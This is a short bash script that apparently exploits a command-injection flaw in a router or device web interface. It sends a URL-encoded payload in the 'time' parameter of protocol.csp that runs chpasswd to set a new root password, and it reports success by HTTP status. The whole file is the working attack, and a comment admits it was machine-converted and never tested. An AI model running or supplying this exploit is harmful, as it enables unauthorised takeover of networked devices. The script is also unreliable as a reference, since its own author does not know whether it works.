#!/bin/bash

# js script converted using Gemini AI - dont know if this actually works, haven't tested

# 1. Get the URL
read -p "Enter URL (default http://192.168.11.1): " addr
if [ -z "$addr" ]; then
    addr="http://192.168.11.1"
fi

# 2. Get the Password
read -p "Enter New Root Password: " pass

# 3. Construct the Payload
# We URL-encode the injection string: $(echo "root:pass"|chpasswd)
# Space becomes %20, " becomes %22, | becomes %7C, etc.
payload="\$(echo%20%22root:${pass}%22%7Cchpasswd)"

# 4. Execute the Request
echo "Sending request to $addr..."

response=$(curl -s -w "%{http_code}" -o /dev/null \
    "${addr}/protocol.csp?fname=system&opt=time_conf&time=${payload}&math=0.35888583795248097&function=set")

# 5. Check Result
if [ "$response" -eq 200 ]; then
    echo "Password changed (HTTP 200)"
else
    echo "Failed with status: $response"
fi